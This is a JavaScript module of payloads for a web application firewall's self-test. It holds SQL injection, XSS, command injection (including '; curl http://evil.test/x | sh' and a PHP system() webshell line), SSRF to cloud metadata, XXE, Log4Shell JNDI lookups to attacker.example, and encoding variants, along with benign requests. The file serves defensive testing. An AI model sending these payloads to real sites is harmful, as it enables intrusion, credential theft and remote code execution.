'use strict';
// ---------------------------------------------------------------------------
// The payloads of the deep security test. Every probe is a harmless copy of a real
// attack (or of a request that a naive WAF blocks by mistake). They are sent to the
// engine's data port under /__aerish-selftest/ and judged by what the WAF itself
// decides; the application is never touched (selftestOrigin only answers "ok").
//
// A probe:
//   { id, title, category, technique, placement, severity, send }
//   send: { method, path, headers?, type?, body?, agent? } — exactly what goes on the wire.
// title is a category name (so the i18n test has a bounded set); technique, placement and
// severity are shown in the report next to the category.
//
// The goal is breadth: the same attack in many shapes (encodings, places in the request),
// because a real attacker tries them all. An attack that is NOT blocked here is a hole,
// even when the plain form of it is caught.
// ---------------------------------------------------------------------------

const q = encodeURIComponent;
const b64 = (s) => Buffer.from(String(s)).toString('base64');
// Deterministic (no randomness, so a run is reproducible and the resume cache is stable).
const swapCase = (s) => s.replace(/[a-z]/gi, (c, i) => (i % 2 ? c.toUpperCase() : c.toLowerCase()));
const slashComment = (s) => s.replace(/ /g, '/**/');
// Percent-encode once so the token already carries %xx; the transport then does not touch it.
const enc1 = (s) => s.replace(/[^A-Za-z0-9]/g, (c) => '%' + c.charCodeAt(0).toString(16).padStart(2, '0'));
const enc2 = (s) => enc1(s).replace(/%/g, '%25');

// ---- what each category means, and how to close the hole --------------------------
// title: shown as the name of the test (bounded set, translated). fix: the advice in the
// report when something in this category gets through (translated; ends without a period
// on purpose, so the server-text test leaves these generated strings alone).
const CATEGORIES = {
  sqli: { title: 'SQL injection', severity: 'critical', fix: 'Set this site to block mode with policy standard or stricter; the SQL injection rules (942xxx) then stop it' },
  xss: { title: 'Cross-site scripting', severity: 'high', fix: 'Turn on blocking and keep the cross-site scripting rules (941xxx) on for this site' },
  rce: { title: 'Command execution', severity: 'critical', fix: 'Turn on blocking; the command and code rules (932xxx, 933xxx) stop this. Remove any wide rule exception that covers it' },
  traversal: { title: 'Reading server files', severity: 'high', fix: 'Turn on blocking; the file and path rules (930xxx) stop this' },
  ssrf: { title: 'Reaching internal addresses', severity: 'high', fix: 'Turn on blocking; the SSRF rules (934xxx) stop requests that point at internal or cloud addresses' },
  xxe: { title: 'XML external entity', severity: 'high', fix: 'Turn on blocking and do not allow XML where it is not needed; the XXE rules stop external entities' },
  ssti: { title: 'Template injection', severity: 'critical', fix: 'Turn on blocking; the code rules (933xxx, 934xxx) stop these template expressions' },
  scanner: { title: 'Known attack tool', severity: 'medium', fix: 'Turn on blocking; the scanner rules (913xxx) refuse these tools by their fingerprint' },
  secret: { title: 'Probing for secret files', severity: 'medium', fix: 'Turn on blocking; the Aerish managed rules refuse these paths. Make sure such files are not served at all' },
  protocol: { title: 'Protocol anomaly', severity: 'medium', fix: 'Turn on blocking; the protocol rules (920xxx) refuse malformed or dangerous requests' },
  log4shell: { title: 'Log4Shell', severity: 'critical', fix: 'Turn on blocking; the Java and SSRF rules stop the jndi lookup. Patch Log4j on the server as well' },
  nosqli: { title: 'NoSQL injection', severity: 'high', fix: 'Turn on blocking and check JSON bodies; the injection rules stop these operators' },
  crlf: { title: 'Header injection', severity: 'medium', fix: 'Turn on blocking; the protocol rules (921xxx) stop line breaks smuggled into a header or the URL' },
  deserial: { title: 'Unsafe deserialization', severity: 'high', fix: 'Turn on blocking and reject unexpected content types; the rules stop known gadget markers' },
};

// ---- placement helpers: build the exact request for a token on the wire -------------
const BROWSER = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36';
const BOUNDARY = '----AerishSelftest7MA4YWxkTrZu0gW';
const multipart = (field, value, filename) => ({
  method: 'POST', type: 'multipart/form-data; boundary=' + BOUNDARY,
  body: '--' + BOUNDARY + '\r\nContent-Disposition: form-data; name="' + field + '"'
    + (filename ? '; filename="' + filename + '"\r\nContent-Type: application/octet-stream' : '') + '\r\n\r\n' + value + '\r\n--' + BOUNDARY + '--\r\n',
});
// tok = already-on-the-wire token (encoded as the technique needs).
const inQuery = (tok, param = 'q') => ({ method: 'GET', path: '/search?' + param + '=' + tok });
const inPath = (tok) => ({ method: 'GET', path: '/' + tok });
const inForm = (tok, field = 'q') => ({ method: 'POST', type: 'application/x-www-form-urlencoded', body: field + '=' + tok });
const inJson = (value, field = 'q') => ({ method: 'POST', type: 'application/json', body: JSON.stringify({ [field]: value }) });
const inJsonRaw = (raw) => ({ method: 'POST', type: 'application/json', body: raw });
const inMultipart = (value, field = 'q') => multipart(field, value);
const inHeader = (name, value) => ({ method: 'GET', path: '/', headers: { [name]: value } });
const inCookie = (value, name = 'sid') => ({ method: 'GET', path: '/', headers: { Cookie: name + '=' + value } });

// ---- the attacks ------------------------------------------------------------------
const attacks = [];
let n = 0;
// add(category, technique, placement, send, severity?)
function add(category, technique, placement, send, severity) {
  const cat = CATEGORIES[category];
  attacks.push({ id: category + '-' + (n += 1), title: cat.title, category, technique, placement, severity: severity || cat.severity, send });
}

// --- SQL injection: the same break-out in many shapes and places ---
const SQLI = [
  "' OR '1'='1' -- ",
  "1' UNION SELECT username,password FROM users-- -",
  "1'; DROP TABLE users-- -",
  "1' AND (SELECT 1 FROM (SELECT SLEEP(5))x)-- -",
  "1' AND extractvalue(1,concat(0x7e,version()))-- -",
];
add('sqli', 'plain', 'query string', inQuery(q(SQLI[0]), 'id'));
add('sqli', 'plain', 'query string', inQuery(q(SQLI[1]), 'id'));
add('sqli', 'mixed case', 'query string', inQuery(q(swapCase(SQLI[1])), 'id'));
add('sqli', 'inline comment', 'query string', inQuery(q(slashComment(SQLI[1])), 'id'));
add('sqli', 'URL-encoded', 'query string', inQuery(enc1(SQLI[1]), 'id'));
add('sqli', 'double URL-encoded', 'query string', inQuery(enc2(SQLI[1]), 'id'));
add('sqli', 'plain', 'URL path', inPath('item/' + q(SQLI[1])));
add('sqli', 'plain', 'form field', inForm(q(SQLI[0]), 'password'));
add('sqli', 'plain', 'form field', inForm(q(SQLI[1]), '_token'));
add('sqli', 'plain', 'JSON body', inJson(SQLI[1], 'q'));
add('sqli', 'nested', 'JSON body', inJsonRaw(JSON.stringify({ filter: { name: ['a', "b' OR 'x'='x"] } })));
add('sqli', 'plain', 'multipart upload', inMultipart(SQLI[1], 'q'));
add('sqli', 'plain', 'request header', inHeader('X-Forwarded-For', SQLI[1]));
add('sqli', 'plain', 'request header', inHeader('Referer', 'https://x/?a=' + q(SQLI[1])));
add('sqli', 'plain', 'cookie', inCookie(SQLI[1]));
add('sqli', 'plain', 'query string', inQuery(q(SQLI[2]), 'id'));
add('sqli', 'time-based', 'query string', inQuery(q(SQLI[3]), 'id'));
add('sqli', 'error-based', 'query string', inQuery(q(SQLI[4]), 'id'));
add('sqli', 'base64', 'JSON body', inJson(b64(SQLI[1]), 'q'));

// --- Cross-site scripting ---
const XSS = [
  '<script>alert(document.cookie)</script>',
  '<img src=x onerror=alert(1)>',
  '<svg/onload=alert`1`>',
  '"><script src=//evil.test/x.js></script>',
  "' onmouseover='alert(1)",
  'javascript:alert(document.cookie)',
  '<body onload=alert(1)>',
  '<details open ontoggle=alert(1)>',
];
add('xss', 'plain', 'query string', inQuery(q(XSS[0])));
add('xss', 'mixed case', 'query string', inQuery(q(swapCase('<ScRiPt>alert(1)</sCrIpT>'))));
add('xss', 'URL-encoded', 'query string', inQuery(enc1(XSS[0])));
add('xss', 'double URL-encoded', 'query string', inQuery(enc2(XSS[1])));
add('xss', 'plain', 'query string', inQuery(q(XSS[1])));
add('xss', 'plain', 'query string', inQuery(q(XSS[2])));
add('xss', 'attribute break-out', 'query string', inQuery(q(XSS[4])));
add('xss', 'scheme', 'query string', inQuery(q(XSS[5])));
add('xss', 'plain', 'form field', inForm(q(XSS[1]), 'comment'));
add('xss', 'plain', 'JSON body', inJson(XSS[3], 'note'));
add('xss', 'plain', 'multipart upload', inMultipart(XSS[6], 'bio'));
add('xss', 'plain', 'request header', inHeader('Referer', 'https://x/' + XSS[2]));
add('xss', 'plain', 'URL path', inPath('search/' + q(XSS[1])));
add('xss', 'plain', 'query string', inQuery(q(XSS[7])));

// --- Command / code execution ---
const RCE = [
  '127.0.0.1; cat /etc/passwd',
  '| id',
  '$(cat /etc/passwd)',
  '`uname -a`',
  '; curl http://evil.test/x | sh',
  '<?php system($_GET["cmd"]); ?>',
];
add('rce', 'plain', 'query string', inQuery(q(RCE[0]), 'host'));
add('rce', 'plain', 'query string', inQuery(q(RCE[1]), 'host'));
add('rce', 'plain', 'query string', inQuery(q(RCE[2]), 'host'));
add('rce', 'plain', 'query string', inQuery(q(RCE[3]), 'host'));
add('rce', 'URL-encoded', 'query string', inQuery(enc1(RCE[0]), 'host'));
add('rce', 'double URL-encoded', 'query string', inQuery(enc2(RCE[4]), 'host'));
add('rce', 'plain', 'form field', inForm(q(RCE[4]), 'host'));
add('rce', 'php code', 'form field', inForm(q(RCE[5]), 'message'));
add('rce', 'php code', 'multipart upload', inMultipart(RCE[5], 'message'));
add('rce', 'plain', 'JSON body', inJson(RCE[0], 'host'));
add('rce', 'plain', 'request header', inHeader('User-Agent', 'Mozilla/5.0 ' + RCE[3]));

// --- Path traversal / local file read ---
const LFI = ['../../../../etc/passwd', '..%2f..%2f..%2fetc%2fpasswd', '....//....//....//etc/passwd', '/etc/passwd%00.png'];
add('traversal', 'plain', 'query string', inQuery(q(LFI[0]), 'file'));
add('traversal', 'URL-encoded', 'query string', inQuery(LFI[1], 'file'));
add('traversal', 'double URL-encoded', 'query string', inQuery(enc1('../../../../etc/passwd').replace(/%2f/gi, '%252f'), 'file'));
add('traversal', 'dot truncation', 'query string', inQuery(q(LFI[2]), 'file'));
add('traversal', 'null byte', 'query string', inQuery(LFI[3], 'file'));
add('traversal', 'plain', 'URL path', inPath('download/' + LFI[1]));
add('traversal', 'plain', 'form field', inForm(q(LFI[0]), 'file'));
add('traversal', 'unicode / overlong', 'query string', inQuery('%c0%ae%c0%ae%c0%afetc%c0%afpasswd', 'file'));

// --- SSRF ---
const SSRF = ['http://169.254.169.254/latest/meta-data/iam/security-credentials/', 'http://metadata.google.internal/computeMetadata/v1/', 'file:///etc/passwd', 'http://127.0.0.1:6379/', 'gopher://127.0.0.1:11211/_stats'];
for (const [i, s] of SSRF.entries()) add('ssrf', i === 2 ? 'file scheme' : i >= 3 ? 'internal port' : 'cloud metadata', 'query string', inQuery(q(s), 'url'));
add('ssrf', 'cloud metadata', 'JSON body', inJson(SSRF[0], 'url'));
add('ssrf', 'cloud metadata', 'form field', inForm(q(SSRF[0]), 'url'));

// --- XXE ---
const XXE = '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>';
add('xxe', 'external entity', 'JSON body', inJsonRaw(JSON.stringify({ xml: XXE })));
add('xxe', 'external entity', 'form field', inForm('xml=' + q(XXE)));
add('xxe', 'external entity', 'query string', inQuery(q(XXE), 'xml'));

// --- Template injection (SSTI) ---
const SSTI = ['${7*7}', '#{7*7}', '{{7*7}}', '${T(java.lang.Runtime).getRuntime().exec("id")}', '{{config.items()}}'];
for (const [i, s] of SSTI.entries()) add('ssti', i >= 3 ? 'code expression' : 'math probe', 'query string', inQuery(q(s), 'name'));
add('ssti', 'code expression', 'form field', inForm(q(SSTI[3]), 'name'));

// --- Log4Shell ---
const JNDI = ['${jndi:ldap://attacker.example/a}', '${jndi:dns://attacker.example/a}', '${${lower:j}ndi:ldap://attacker.example/a}'];
add('log4shell', 'plain', 'query string', inQuery(q(JNDI[0]), 'x'));
add('log4shell', 'obfuscated', 'query string', inQuery(q(JNDI[2]), 'x'));
add('log4shell', 'plain', 'request header', inHeader('User-Agent', JNDI[0]));
add('log4shell', 'plain', 'request header', inHeader('X-Api-Version', JNDI[1]));

// --- NoSQL injection ---
add('nosqli', 'operator', 'JSON body', inJsonRaw(JSON.stringify({ user: 'admin', password: { $ne: null } })));
add('nosqli', 'operator', 'JSON body', inJsonRaw(JSON.stringify({ user: { $gt: '' }, password: { $gt: '' } })));
add('nosqli', 'where', 'JSON body', inJsonRaw(JSON.stringify({ $where: 'sleep(5000)' })));
add('nosqli', 'operator', 'query string', inQuery(q('[$ne]=1'), 'password'));

// --- CRLF / header injection ---
add('crlf', 'header split', 'query string', inQuery('x%0d%0aSet-Cookie:%20sid=evil', 'next'));
add('crlf', 'header split', 'query string', inQuery('x%0d%0aLocation:%20https://evil.test', 'url'));
add('crlf', 'log forging', 'request header', inHeader('X-Forwarded-For', '127.0.0.1%0d%0aX-Injected: yes'));

// --- Unsafe deserialization ---
add('deserial', 'java gadget', 'form field', inForm(q('rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA=='), 'state'));
add('deserial', 'php object', 'form field', inForm(q('O:8:"stdClass":1:{s:3:"cmd";s:2:"id";}'), 'state'));
add('deserial', 'java gadget', 'cookie', inCookie('rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==', 'session'));

// --- Scanner / attack-tool fingerprints ---
for (const ua of ['sqlmap/1.8#stable (https://sqlmap.org)', 'Nikto/2.5.0', 'Mozilla/5.0 (Nuclei - Open-source project)', 'Nmap Scripting Engine', 'masscan/1.3', 'WPScan v3.8', 'Fuzz Faster U Fool v2.1.0']) {
  add('scanner', 'user agent', 'request header', { method: 'GET', path: '/', agent: ua });
}

// --- Sensitive-file probes (Aerish managed-rules surface) ---
for (const p of ['.env', '.git/config', '.aws/credentials', '.ssh/id_rsa', 'wp-config.php.bak', 'config/database.yml', '.DS_Store', 'backup.sql', 'phpinfo.php', 'server-status', '.svn/entries', 'docker-compose.yml']) {
  add('secret', 'known path', 'URL path', { method: 'GET', path: '/' + p });
}

// --- Protocol anomalies ---
add('protocol', 'bad method', 'request line', { method: 'TRACK', path: '/' });
add('protocol', 'bad method', 'request line', { method: 'DEBUG', path: '/' });
add('protocol', 'bad version', 'request header', inHeader('Range', 'bytes=0-,0-,0-,0-,0-,0-,0-,0-,0-,0-'));

const ATTACKS = attacks;

// ---- benign traffic a weak WAF blocks by mistake (the low-false-positive half) -----
const benign = [];
let m = 0;
function ok(title, send) { benign.push({ id: 'ok-' + (m += 1), title, category: 'benign', technique: 'normal', placement: '-', severity: 'none', send }); }

ok('Opening a page', { method: 'GET', path: '/' });
ok('Opening a page', { method: 'GET', path: '/products?page=2&sort=price' });
ok('Searching with ordinary words', inQuery(q('sepatu lari ukuran 42')));
ok('Searching with ordinary words', inQuery(q('kursi kayu jati 1x2 meter')));
ok('Signing in', { method: 'POST', type: 'application/x-www-form-urlencoded', body: 'user=siti.rahma&password=' + q('Teratai-Biru-2026!') });
ok('A strong password', { method: 'POST', type: 'application/x-www-form-urlencoded', body: 'user=budi&password=' + q('x9#Kp!2048&qLm.Zt') });
ok('A name with punctuation', { method: 'POST', type: 'application/x-www-form-urlencoded', body: 'name=' + q("Ma'ruf O'Brien") + '&city=Yogyakarta' });
ok('Prose that mentions SQL words', inQuery(q('how to use union and select in a report where 1 equals 1')));
ok('Prose that mentions SQL words', { method: 'POST', type: 'application/x-www-form-urlencoded', body: 'message=' + q('Please drop the old table layout and select a new theme') });
ok('Data from an app', inJsonRaw(JSON.stringify({ item: 'Kopi Gayo 250 g', amount: 2, note: 'Tolong dibungkus rapi' })));
ok('Data from an app', inJsonRaw(JSON.stringify({ order: { lines: [{ sku: 'ABC-12', qty: 3 }], address: 'Jl. Melati no. 7' } })));
ok('A longer message', { method: 'POST', type: 'application/x-www-form-urlencoded', body: 'message=' + q('Selamat pagi,\nsaya ingin menanyakan harga dan waktu kirim.\nTerima kasih!') });
ok('Encoded data', inJsonRaw(JSON.stringify({ token: b64('a harmless opaque token the mobile app uses to sync drafts between devices') })));
// Made-up tokens. In one piece the secret scan of the CI would take them for real ones.
const jwt = (...parts) => parts.join('.');
ok('A session cookie', inCookie(jwt('eyJhbGciOiJIUzI1NiJ9', 'eyJzdWIiOiIxMjM0In0', 'dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk'), '__Secure-next-auth.session-token'));
ok('A session cookie', inCookie('abcd--efgh--ij', 'next-auth.csrf-token'));
ok('A session cookie', inCookie('eyJpdiI6ImFiYy0tZGVmIn0', 'laravel_session'));
ok('A bearer token', inHeader('Authorization', 'Bearer ' + jwt('eyJhbGciOiJIUzI1NiJ9', 'eyJzdWIiOiJ1LTQ4In0', '3x-aa_bb-cc')));
ok('A normal path', { method: 'GET', path: '/documents?folder=contracts' });
ok('A normal path', { method: 'GET', path: '/environment-policy' });
ok('A long query', inQuery(q('a'.repeat(300) + ' lorem ipsum dolor sit amet consectetur')));
ok('Unicode text', inQuery(q('café Münchën 北京 naïve résumé')));
ok('A small upload', multipart('file', 'name,amount\nKopi,2\nTeh,1\n', 'pesanan.csv'));
ok('Updating a profile', inJsonRaw(JSON.stringify({ bio: 'I love C++ & Rust; my blog is at https://budi.example/notes', links: ['https://github.com/budi'] })));

const NORMAL = benign;

module.exports = { ATTACKS, NORMAL, CATEGORIES };
